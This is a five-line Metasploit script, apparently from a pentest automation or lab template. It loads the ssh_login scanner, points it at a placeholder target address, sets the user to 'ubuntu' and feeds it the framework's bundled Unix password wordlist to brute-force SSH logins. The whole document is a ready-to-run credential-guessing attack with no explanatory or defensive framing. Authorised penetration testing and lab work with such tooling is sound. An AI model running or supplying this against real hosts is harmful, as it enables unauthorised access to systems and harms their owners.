use auxiliary/scanner/ssh/ssh_login
set RHOST ${target_ip}
set USERNAME ubuntu
set PASS_FILE /opt/metasploit-framework/embedded/framework/data/wordlists/unix_passwords.txt
run